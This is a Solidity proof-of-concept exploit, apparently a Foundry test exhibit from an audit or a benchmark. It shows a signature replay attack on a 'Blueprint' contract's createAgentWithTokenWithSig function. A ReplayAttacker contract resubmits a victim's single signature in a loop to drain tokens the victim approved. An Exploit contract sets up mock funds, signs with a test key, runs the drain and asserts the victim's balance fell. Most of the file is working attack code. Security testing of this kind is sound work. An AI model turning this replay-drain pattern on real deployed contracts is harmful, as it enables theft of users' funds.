// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

interface IBlueprintReplay_394_L09_r1 {
    function createAgentWithTokenWithSig(
        bytes32 projectId,
        string memory base64Proposal,
        address privateWorkerAddress,
        string memory serverURL,
        address tokenAddress,
        bytes memory signature
    ) external returns (bytes32);
}

contract ReplayAttacker_394_L09_r1 {
    function drain(
        address blueprint,
        bytes32 projectId,
        string memory base64Proposal,
        address privateWorkerAddress,
        string memory serverURL,
        address tokenAddress,
        bytes memory signature,
        uint256 attempts
    ) external {
        for (uint256 i = 0; i < attempts; i++) {
            try IBlueprintReplay_394_L09_r1(blueprint).createAgentWithTokenWithSig(
                projectId, base64Proposal, privateWorkerAddress, serverURL, tokenAddress, signature
            ) returns (bytes32) {
                // keep trying to replay
            } catch {
                // continue looping
            }
        }
    }
}

contract Exploit_394_L09_r1 is ExhibitHarness {
    uint256 private constant COST = 100e18;
    uint256 private constant VICTIM_FUNDS = 1000e18;

    function exploit() internal override {
        uint256 victimPk = 0xB0B;
        address victim = vm.addr(victimPk);
        ReplayAttacker_394_L09_r1 attacker = new ReplayAttacker_394_L09_r1();

        _victim(victim);
        _attacker(address(attacker));
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        _setupPayment();

        mockToken.mint(victim, VICTIM_FUNDS);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 projectId = bytes32(uint256(0x1234));
        string memory proposal = "base64Proposal";
        string memory serverURL = "serverURL";
        bytes memory sig = _sign(victimPk, projectId, proposal, serverURL);

        uint256 beforeBal = mockToken.balanceOf(victim);
        attacker.drain(
            address(blueprint),
            projectId,
            proposal,
            address(0),
            serverURL,
            address(mockToken),
            sig,
            10
        );
        uint256 afterBal = mockToken.balanceOf(victim);

        assertLt(afterBal, beforeBal - COST, "replay did not drain victim");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _sign(uint256 pk, bytes32 projectId, string memory proposal, string memory serverURL)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}
